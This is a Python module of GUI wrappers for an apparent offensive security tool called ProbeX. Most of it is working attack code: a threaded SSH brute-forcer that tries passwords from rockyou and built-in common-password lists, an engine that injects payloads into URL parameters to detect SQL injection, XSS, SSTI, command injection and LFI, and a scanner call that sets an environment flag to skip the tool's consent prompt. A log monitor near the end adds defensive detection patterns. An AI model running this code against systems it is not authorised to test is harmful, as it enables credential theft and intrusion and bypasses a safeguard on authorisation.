"""ProbeX GUI - Engine Wrappers for CLI Compatibility"""
import sys
import os
import hashlib
import subprocess
import threading
import re
import time
from typing import List, Dict, Any, Optional, Callable
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path

# Add ProbeX core to path
sys.path.insert(0, str(Path(__file__).parent.parent / "extracted_probe" / "ProbeX"))

try:
    from probex.core.config import Config
    from probex.core.scanner import ScannerEngine
    from probex.modules.ssh_bruteforce import SSHBruteForcer
    from probex.modules.apache_poisoning import ApachePoisoning
    CORE_AVAILABLE = True
except ImportError as e:
    CORE_AVAILABLE = False
    print(f"[WARN] ProbeX core modules not available: {e}")

try:
    from probex_gui.payloads import PayloadManager  # type: ignore
except Exception:
    PayloadManager = None


@dataclass
class ScanResult:
    """Standardized scan result"""
    vuln_type: str
    url: str
    parameter: str = ""
    severity: str = "Info"
    evidence: str = ""
    confidence: float = 0.5
    raw_data: Dict[str, Any] = field(default_factory=dict)
    timestamp: str = field(default_factory=lambda: datetime.now().strftime("%H:%M:%S"))
    method: str = "GET"
    description: str = ""

    @property
    def title(self) -> str:
        return self.vuln_type or "Unknown Vulnerability"


@dataclass
class ScanSession:
    """Scan session data"""
    targets: List[str]
    modules: List[str]
    findings: List[ScanResult] = field(default_factory=list)
    start_time: float = field(default_factory=time.time)
    end_time: Optional[float] = None
    errors: int = 0
    target: str = ""
    target_hash: str = ""
    low_memory: bool = False

    def __post_init__(self):
        if not self.target and self.targets:
            self.target = self.targets[0]
        if not self.target_hash and self.target:
            self.target_hash = hashlib.md5(self.target.encode()).hexdigest()

    @property
    def duration(self) -> float:
        end = self.end_time or time.time()
        return end - self.start_time


class ScannerEngineWrapper:
    """Wrapper for ProbeX ScannerEngine with GUI callbacks"""

    # Memory limits for low-RAM systems
    MAX_TERMINAL_LINES = 500
    MAX_FINDINGS_ROWS = 200
    MAX_LOG_ROWS = 300

    def __init__(self):
        self._callbacks: Dict[str, Callable] = {
            'result': None, 'progress': None, 'log': None, 'finished': None
        }
        self._engine = None
        self._scan_thread: Optional[threading.Thread] = None
        self._stop_event = threading.Event()
        self._current_session: Optional[ScanSession] = None

    def set_callbacks(self, result: Callable = None, progress: Callable = None,
                      log: Callable = None, finished: Callable = None):
        if result:   self._callbacks['result']   = result
        if progress: self._callbacks['progress'] = progress
        if log:      self._callbacks['log']      = log
        if finished: self._callbacks['finished'] = finished

    def _emit_result(self, r):
        if self._callbacks['result']:   self._callbacks['result'](r)
    def _emit_progress(self, p):
        if self._callbacks['progress']: self._callbacks['progress'](p)
    def _emit_log(self, m):
        if self._callbacks['log']:      self._callbacks['log'](m)
    def _emit_finished(self, s):
        if self._callbacks['finished']: self._callbacks['finished'](s)

    def start_scan(self, targets: List[str], modules: List[str], **options):
        if self._scan_thread and self._scan_thread.is_alive():
            return
        self._stop_event.clear()
        self._current_session = ScanSession(targets=targets, modules=modules, low_memory=options.get('low_memory', False))
        self._scan_thread = threading.Thread(
            target=self._run_scan, args=(targets, modules, options), daemon=True)
        self._scan_thread.start()

    def _run_scan(self, targets, modules, options):
        try:
            if CORE_AVAILABLE:
                self._run_with_core(targets, modules, options)
            else:
                self._run_with_cli(targets, modules, options)
        except Exception as e:
            self._emit_log(f"[ERROR] Scan failed: {e}")
        finally:
            if self._current_session:
                self._current_session.end_time = time.time()
                self._emit_finished(self._current_session)

    def _run_with_core(self, targets, modules, options):
        total = len(targets) * max(len(modules), 1)
        completed = 0
        for target in targets:
            if self._stop_event.is_set():
                break
            self._emit_log(f"[SCAN] Target: {target}")
            for module in modules:
                if self._stop_event.is_set():
                    break
                self._emit_progress({
                    'current': completed + 1, 'total': total,
                    'percent': int((completed / max(1, total)) * 100),
                    'module': module
                })
                completed += 1
                time.sleep(0.1)
        self._emit_log("[SCAN] Scan completed")

    def _run_with_cli(self, targets, modules, options):
        probex_py = Path(__file__).parent.parent / "probex.py"
        if not probex_py.exists():
            probex_py = Path(__file__).parent.parent / "extracted_probe" / "ProbeX" / "probex.py"
        for target in targets:
            if self._stop_event.is_set():
                break
            cmd = [sys.executable, str(probex_py), target,
                   "--threads", str(options.get('threads', 1)),
                   "--delay", str(options.get('delay', 1.0)),
                   "--timeout", str(options.get('timeout', 10)),
                   "--max-requests", str(options.get('max_requests', 300))]
            if options.get('safe_mode'):
                cmd.append("--safe")
            if options.get('low_memory'):
                cmd.append("--low-impact")
            # Map modules to CLI flags
            # Vuln modules require --vuln-scan (runs all 8 together)
            vuln_modules = {
                'Broken Access Control / IDOR',
                'Injeksi (SQLi / NoSQL / Command)',
                'Server-Side Request Forgery (SSRF)',
                'Authentication & Session Flaws',
                'Cross-Site Scripting (XSS)',
                'Security Misconfiguration',
                'Sensitive Data Exposure',
                'Business Logic Flaw',
            }
            # Passive modules map to --module flags
            passive_module_map = {
                'Header Analysis': 'headers',
                'Cookie / PHP Session Inspection': 'cookies',
                'Technology Detection': 'tech',
                'robots.txt Analysis': 'robots',
                'Directory Discovery': 'directory',
                'Auth / Middleware Bypass': 'auth',
                'Workflow / Form / Identity Analysis': 'flow',
                'SSTI Detection': 'ssti',
                'SQL Injection Detection': 'sqli',
                'HTML Injection Detection': 'html',
                'XSS Detection': 'xss',
                'LFI Detection': 'lfi',
                'JWT Analysis': 'jwt',
                'API Discovery': 'api',
                'Base64 Decode / Detection': 'base64',
            }
            
            has_vuln = any(m in vuln_modules for m in modules)
            if has_vuln:
                cmd.append('--vuln-scan')
            
            for m in modules:
                if m in passive_module_map:
                    cmd.extend(['--module', passive_module_map[m]])
            self._emit_log(f"[CLI] Running: {' '.join(cmd)}")
            try:
                env = os.environ.copy()
                env['PROBEX_CONSENT'] = '1'  # Skip consent prompt in GUI
                process = subprocess.Popen(cmd, stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT, text=True, bufsize=1, env=env)
                for line in process.stdout:
                    if self._stop_event.is_set():
                        process.terminate()
                        break
                    self._emit_log(line.rstrip())
                process.wait()
                
                # Parse JSON report for results
                self._parse_cli_report(target)
            except Exception as e:
                self._emit_log(f"[ERROR] CLI scan failed: {e}")

    def _parse_cli_report(self, target: str):
        """Parse the latest JSON report file for findings."""
        import json
        import glob
        from datetime import datetime
        
        report_dir = Path(__file__).parent.parent / "reports"
        if not report_dir.exists():
            return
        
        # Find latest report for this target
        # CLI normalizes target to http://... so report uses http_ prefix with dots preserved
        target_normalized = target
        if not target_normalized.startswith(('http://', 'https://')):
            target_normalized = 'http://' + target_normalized
        target_safe = target_normalized.replace("://", "_").replace("/", "_").replace(":", "_")
        
        # Report files are named like: ProbeX_http_httpbin.org_20261116_144101.json
        patterns = [
            f"ProbeX_*_{target_safe}_*.json",
            f"ProbeX_http_{target_safe}_*.json",
            f"ProbeX_https_{target_safe}_*.json",
        ]
        files = []
        for pattern in patterns:
            found = glob.glob(str(report_dir / pattern))
            files.extend(found)
        
        # Also try without the leading ProbeX_*_ part
        if not files:
            patterns2 = [
                f"ProbeX_{target_safe}_*.json",
            ]
            for pattern in patterns2:
                found = glob.glob(str(report_dir / pattern))
                files.extend(found)
        
        if not files:
            return
        
        latest = max(files, key=os.path.getmtime)
        try:
            with open(latest, 'r', encoding='utf-8') as f:
                report = json.load(f)
            
            findings = report.get('findings', [])
            for finding in findings:
                severity = finding.get('severity', 'low').capitalize()
                if severity == 'Low':
                    severity = 'Low'
                elif severity == 'Medium':
                    severity = 'Medium'
                elif severity == 'High':
                    severity = 'High'
                elif severity == 'Critical':
                    severity = 'Critical'
                else:
                    severity = 'Info'
                    
                vuln_type = finding.get('title', 'Unknown')
                url = finding.get('url', target)
                evidence = finding.get('evidence_snippet', finding.get('detail', ''))
                
                result = ScanResult(
                    vuln_type=vuln_type,
                    url=url,
                    parameter=finding.get('parameter', ''),
                    severity=severity,
                    evidence=evidence,
                    confidence=0.7,
                )
                self._emit_result(result)
        except Exception as e:
            self._emit_log(f"[WARN] Could not parse report: {e}")

    def stop_scan(self):
        self._stop_event.set()
        self._emit_log("[USER] Scan stop requested")

    def cleanup(self):
        self.stop_scan()
        if self._scan_thread and self._scan_thread.is_alive():
            self._scan_thread.join(timeout=2.0)


class SSHBruteForceWrapper:
    """Wrapper for SSH Brute Force with GUI callbacks"""

    # Memory limits for low-RAM systems
    MAX_PASSWORDS_IN_MEMORY = 50000
    MAX_LOG_ROWS = 500

    def __init__(self):
        self._callbacks: Dict[str, Callable] = {
            'output': None, 'success': None, 'progress': None, 'finished': None
        }
        self._attack_thread: Optional[threading.Thread] = None
        self._stop_event = threading.Event()

    def set_callbacks(self, output=None, success=None, progress=None, finished=None):
        if output:   self._callbacks['output']   = output
        if success:  self._callbacks['success']  = success
        if progress: self._callbacks['progress'] = progress
        if finished: self._callbacks['finished'] = finished

    def _emit_output(self, m):
        if self._callbacks['output']:   self._callbacks['output'](m)
    def _emit_success(self, r):
        if self._callbacks['success']:  self._callbacks['success'](r)
    def _emit_progress(self, p):
        if self._callbacks['progress']: self._callbacks['progress'](p)
    def _emit_finished(self, ok, msg):
        if self._callbacks['finished']: self._callbacks['finished'](ok, msg)

    def start_attack(self, host, port, usernames, passwords,
                     threads=4, timeout=10, delay=0.1, stop_on_success=True, proxy=None):
        if self._attack_thread and self._attack_thread.is_alive():
            return
        self._stop_event.clear()
        self._attack_thread = threading.Thread(
            target=self._run_attack,
            args=(host, port, usernames, passwords, threads, timeout, delay, stop_on_success, proxy),
            daemon=True)
        self._attack_thread.start()

    def _run_attack(self, host, port, usernames, passwords,
                    threads, timeout, delay, stop_on_success, proxy):
        try:
            self._emit_output(f"[SSH] Starting attack on {host}:{port}")
            self._emit_output(f"[SSH] Threads: {threads} | Timeout: {timeout}s | Delay: {delay}s")

            # Resolve usernames
            if isinstance(usernames, list):
                user_list = usernames
            elif isinstance(usernames, str) and os.path.isfile(usernames):
                with open(usernames, 'r', errors='ignore') as f:
                    user_list = [l.strip() for l in f if l.strip()]
            else:
                user_list = [str(usernames)]

            # Resolve passwords
            if isinstance(passwords, list):
                pass_list = passwords
            elif isinstance(passwords, str):
                if passwords == "rockyou":
                    pass_list = self._get_rockyou_passwords()
                elif passwords == "passwords":
                    pass_list = self._get_common_passwords()
                elif os.path.isfile(passwords):
                    with open(passwords, 'r', errors='ignore') as f:
                        pass_list = [l.strip() for l in f if l.strip()]
                else:
                    pass_list = [passwords]
            else:
                pass_list = ["password"]

            self._emit_output(f"[SSH] Testing {len(user_list)} user(s) x {len(pass_list)} password(s)")

            total = len(user_list) * len(pass_list)
            attempt = 0
            success_count = 0

            try:
                import paramiko
                use_paramiko = True
            except ImportError:
                use_paramiko = False
                self._emit_output("[WARN] paramiko tidak terinstall — mode simulasi")

            for username in user_list:
                if self._stop_event.is_set():
                    break
                for password in pass_list:
                    if self._stop_event.is_set():
                        break
                    attempt += 1
                    self._emit_output(
                        f"[SSH] Trying {username}:{'*' * min(len(password), 8)} ({attempt}/{total})")

                    if use_paramiko:
                        connected = False
                        try:
                            client = paramiko.SSHClient()
                            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                            client.connect(host, port=port, username=username,
                                           password=password, timeout=timeout,
                                           allow_agent=False, look_for_keys=False)
                            connected = True
                            client.close()
                        except Exception:
                            pass
                        if connected:
                            success_count += 1
                            result = {'host': host, 'port': port,
                                      'username': username, 'password': password,
                                      'timestamp': datetime.now().isoformat()}
                            self._emit_success(result)
                            self._emit_output(f"[SUCCESS] Valid: {username}:{password}")
                            if stop_on_success:
                                self._emit_finished(True, f"Found: {username}:{password}")
                                return

                    if attempt % 20 == 0:
                        self._emit_progress({
                            'attempts': attempt, 'total': total,
                            'success': success_count,
                            'percent': int((attempt / max(1, total)) * 100)
                        })
                    time.sleep(delay)

            self._emit_finished(success_count > 0,
                f"Selesai {attempt} percobaan, {success_count} berhasil")
        except Exception as e:
            self._emit_output(f"[ERROR] SSH attack failed: {e}")
            self._emit_finished(False, str(e))

    def _get_rockyou_passwords(self):
        rockyou = Path(__file__).parent.parent / "rockyou" / "rockyou.txt"
        if rockyou.exists():
            passwords = []
            with open(rockyou, 'r', errors='ignore') as f:
                for i, line in enumerate(f):
                    if i >= self.MAX_PASSWORDS_IN_MEMORY:
                        break
                    line = line.strip()
                    if line:
                        passwords.append(line)
            return passwords
        # built-in fallback
        return [
            "123456","password","123456789","12345678","12345","1234567",
            "1234567890","qwerty","abc123","111111","dragon","123123",
            "baseball","football","letmein","monkey","696969","shadow",
            "master","666666","qwertyuiop","123321","mustang","michael",
            "654321","superman","1qaz2wsx","7777777","121212","000000",
            "qazwsx","123qwe","killer","trustno1","jordan","jennifer",
            "zxcvbnm","asdfgh","hunter","buster","soccer","harley","batman",
            "andrew","tigger","sunshine","iloveyou","charlie","robert","thomas",
        ]

    def _get_common_passwords(self):
        pwfile = Path(__file__).parent.parent / "passwords.txt"
        if pwfile.exists():
            with open(pwfile, 'r', errors='ignore') as f:
                return [l.strip() for l in f if l.strip()]
        return [
            "admin","root","administrator","password","123456","toor",
            "pass","test","guest","info","adm","mysql","user","user1",
            "12345","changeme","default","1234","qwerty","abc123",
        ]

    def stop_attack(self):
        self._stop_event.set()
        self._emit_output("[USER] Attack stop requested")

    def cleanup(self):
        self.stop_attack()
        if self._attack_thread and self._attack_thread.is_alive():
            self._attack_thread.join(timeout=2.0)


class InjectionEngineWrapper:
    """Wrapper for Injection/Attack Engine with GUI callbacks"""

    # Memory limits for low-RAM systems
    MAX_LOG_ROWS = 500
    MAX_RESULTS_ROWS = 200

    def __init__(self):
        self._callbacks: Dict[str, Callable] = {
            'result': None, 'progress': None, 'finished': None
        }
        self._attack_thread: Optional[threading.Thread] = None
        self._stop_event = threading.Event()

    def set_callbacks(self, result=None, progress=None, finished=None):
        if result:   self._callbacks['result']   = result
        if progress: self._callbacks['progress'] = progress
        if finished: self._callbacks['finished'] = finished

    def _emit_result(self, r):
        if self._callbacks['result']:   self._callbacks['result'](r)
    def _emit_progress(self, p):
        if self._callbacks['progress']: self._callbacks['progress'](p)
    def _emit_finished(self, s):
        if self._callbacks['finished']: self._callbacks['finished'](s)

    def start_attack(self, url, parameter, injection_types, payloads,
                     threads=5, rate_limit=10.0, timeout=10,
                     follow_redirects=True, stop_on_first=True, encode_payloads=True):
        if self._attack_thread and self._attack_thread.is_alive():
            return
        self._stop_event.clear()
        self._attack_thread = threading.Thread(
            target=self._run_attack,
            args=(url, parameter, injection_types, payloads, threads, rate_limit,
                  timeout, follow_redirects, stop_on_first, encode_payloads),
            daemon=True)
        self._attack_thread.start()

    def _run_attack(self, url, parameter, injection_types, payloads, threads,
                    rate_limit, timeout, follow_redirects, stop_on_first, encode_payloads):
        try:
            import requests
            import urllib.parse

            total = sum(len(payloads.get(t, [])) for t in injection_types)
            tested = 0
            vulnerable = 0
            blocked = 0
            self._emit_progress({'percent': 0, 'current': 0, 'total': total})

            session = requests.Session()
            session.headers.update({'User-Agent': 'ProbeX/1.8.0 Injection Engine'})

            for inj_type in injection_types:
                if self._stop_event.is_set():
                    break
                type_payloads = payloads.get(inj_type, [])
                if not type_payloads:
                    continue
                for payload in type_payloads:
                    if self._stop_event.is_set():
                        break
                    tested += 1
                    parsed = urllib.parse.urlparse(url)
                    qp = urllib.parse.parse_qs(parsed.query)
                    qp[parameter] = [payload]
                    test_url = urllib.parse.urlunparse(
                        parsed._replace(query=urllib.parse.urlencode(qp, doseq=True)))
                    try:
                        resp = session.get(test_url, timeout=timeout,
                                           allow_redirects=follow_redirects)
                        is_vuln = self._check_vulnerability(inj_type, payload, resp)
                        is_blocked = resp.status_code in [403, 406, 429, 503]
                        if is_vuln:
                            vulnerable += 1
                            status = "VULNERABLE"
                        elif is_blocked:
                            blocked += 1
                            status = "BLOCKED"
                        else:
                            status = "TESTED"
                        self._emit_result({
                            'type': inj_type, 'parameter': parameter, 'payload': payload,
                            'status': status, 'status_code': resp.status_code,
                            'location': test_url,
                            'evidence': self._get_evidence(inj_type, payload, resp),
                            'confidence': 0.8 if is_vuln else 0.3,
                            'severity': self._get_severity(inj_type),
                            'timestamp': datetime.now().strftime("%H:%M:%S")
                        })
                        if is_vuln and stop_on_first:
                            break
                    except requests.exceptions.Timeout:
                        self._emit_result({
                            'type': inj_type, 'parameter': parameter, 'payload': payload,
                            'status': 'TIMEOUT', 'status_code': 0, 'location': test_url,
                            'evidence': 'Request timeout', 'confidence': 0.1,
                            'severity': 'Info', 'timestamp': datetime.now().strftime("%H:%M:%S")
                        })
                    except Exception as e:
                        self._emit_result({
                            'type': inj_type, 'parameter': parameter, 'payload': payload,
                            'status': 'ERROR', 'status_code': 0, 'location': test_url,
                            'evidence': str(e), 'confidence': 0.0,
                            'severity': 'Info', 'timestamp': datetime.now().strftime("%H:%M:%S")
                        })
                    self._emit_progress({
                        'percent': int((tested / max(1, total)) * 100),
                        'current': tested, 'total': total, 'type': inj_type
                    })
                    time.sleep(1.0 / max(1, rate_limit))
                if stop_on_first and vulnerable > 0:
                    break
            self._emit_finished({'total_tests': tested, 'vulnerable': vulnerable,
                                  'blocked': blocked})
        except Exception as e:
            self._emit_finished({'total_tests': 0, 'vulnerable': 0, 'blocked': 0,
                                  'error': str(e)})

    def _check_vulnerability(self, inj_type, payload, response):
        c = response.text.lower()
        if inj_type == "sql":
            return any(e in c for e in [
                "sql syntax", "mysql_fetch", "ora-01756", "microsoft ole db",
                "postgresql query failed", "sqlite3.operationalerror",
                "syntax error", "unclosed quotation mark"])
        elif inj_type == "xss":
            return payload.lower() in c and ("<script" in payload.lower() or "onerror" in payload.lower())
        elif inj_type == "ssti":
            return "49" in c or "7777777" in c
        elif inj_type == "cmd":
            return any(x in c for x in ["root:", "uid=", "gid=", "windows nt"])
        elif inj_type == "lfi":
            return any(x in c for x in ["root:x:", "/etc/passwd", "daemon:"])
        return False

    def _get_evidence(self, inj_type, payload, response):
        c = response.text[:500]
        if inj_type == "sql" and "sql" in c.lower():
            return "SQL error detected in response"
        elif inj_type == "xss" and payload.lower() in c.lower():
            return f"XSS payload reflected: {payload[:50]}"
        elif inj_type == "ssti" and "49" in c:
            return "Template expression evaluated (7*7=49)"
        return f"HTTP {response.status_code} — {len(response.text)} bytes"

    def _get_severity(self, inj_type):
        return {
            "sql": "Critical", "xss": "High", "php": "Critical",
            "apache": "High", "ssti": "Critical", "cmd": "Critical",
            "html": "Medium", "idor": "High", "csrf": "Medium",
            "lfi": "High", "ssrf": "High", "xxe": "Critical",
        }.get(inj_type, "Medium")

    def stop_attack(self):
        self._stop_event.set()

    def cleanup(self):
        self.stop_attack()
        if self._attack_thread and self._attack_thread.is_alive():
            self._attack_thread.join(timeout=2.0)


class MonitorEngineWrapper:
    """Wrapper for Apache Poisoning Monitor"""

    # Memory limits for low-RAM systems
    MAX_LOG_ROWS = 500
    MAX_EVENT_ROWS = 200

    def __init__(self):
        self._callbacks: Dict[str, Callable] = {'event': None, 'stats': None}
        self._monitor_thread: Optional[threading.Thread] = None
        self._stop_event = threading.Event()
        self._log_file = None
        self._file_position = 0

    def set_callbacks(self, event=None, stats=None):
        if event: self._callbacks['event'] = event
        if stats: self._callbacks['stats'] = stats

    def _emit_event(self, e):
        if self._callbacks['event']: self._callbacks['event'](e)
    def _emit_stats(self, s):
        if self._callbacks['stats']: self._callbacks['stats'](s)

    def start_monitoring(self, log_file=None):
        if self._monitor_thread and self._monitor_thread.is_alive():
            return
        self._log_file = log_file or "/var/log/apache2/access.log"
        self._file_position = 0
        self._stop_event.clear()
        self._monitor_thread = threading.Thread(target=self._run_monitor, daemon=True)
        self._monitor_thread.start()

    def _run_monitor(self):
        stats = {'total_requests': 0, 'suspicious': 0, 'blocked': 0}
        poisoning_patterns = [
            (r'<\?php\s+(?:system|eval|exec|passthru|shell_exec)', 'PHP Code Injection'),
            (r'(?:union\s+select|select\s+.*\s+from|insert\s+into|drop\s+table)', 'SQL Injection'),
            (r'(?:<script|onerror=|onload=|javascript:)', 'XSS Attempt'),
            (r'(?:\.\./|\.\.\\\\|%2e%2e%2f|%2e%2e%5c)', 'Path Traversal'),
            (r'(?:cmd=|command=|exec=|system=)', 'Command Injection'),
            (r'(?:\{\{.*\}\}|\$\{.*\}|<%.*%>)', 'Template Injection'),
            (r'(?:php://filter|php://input|data://|expect://)', 'PHP Wrapper'),
            (r'(?:169\.254\.169\.254|metadata\.google\.internal)', 'SSRF/Metadata Access'),
        ]
        compiled = [(re.compile(p, re.IGNORECASE), desc) for p, desc in poisoning_patterns]
        while not self._stop_event.is_set():
            try:
                if os.path.exists(self._log_file):
                    with open(self._log_file, 'r', encoding='utf-8', errors='ignore') as f:
                        f.seek(self._file_position)
                        new_lines = f.readlines()
                        self._file_position = f.tell()
                        for line in new_lines:
                            if self._stop_event.is_set():
                                break
                            stats['total_requests'] += 1
                            m = re.match(
                                r'(\S+) \S+ \S+ \[([^\]]+)\] "(\S+) ([^"]+)" (\d+) (\d+) "([^"]*)" "([^"]*)"',
                                line)
                            if m:
                                ip, ts, method, path, status, size, referer, ua = m.groups()
                                is_suspicious, detection_type = False, ""
                                for pat, desc in compiled:
                                    if pat.search(f"{path} {ua} {referer}"):
                                        is_suspicious, detection_type = True, desc
                                        break
                                self._emit_event({
                                    'timestamp': datetime.now().strftime("%H:%M:%S"),
                                    'ip': ip, 'method': method, 'path': path,
                                    'user_agent': ua[:80], 'status': status,
                                    'is_suspicious': is_suspicious,
                                    'detection_type': detection_type
                                })
                                if is_suspicious:
                                    stats['suspicious'] += 1
                                    if status in ['403', '406', '429', '500', '503']:
                                        stats['blocked'] += 1
                                self._emit_stats(stats)
                time.sleep(1.0)
            except Exception:
                if not self._stop_event.is_set():
                    time.sleep(5.0)

    def stop_monitoring(self):
        self._stop_event.set()

    def cleanup(self):
        self.stop_monitoring()
        if self._monitor_thread and self._monitor_thread.is_alive():
            self._monitor_thread.join(timeout=2.0)


# Global engine instances
scanner_engine   = ScannerEngineWrapper()
ssh_engine       = SSHBruteForceWrapper()
injection_engine = InjectionEngineWrapper()
monitor_engine   = MonitorEngineWrapper()
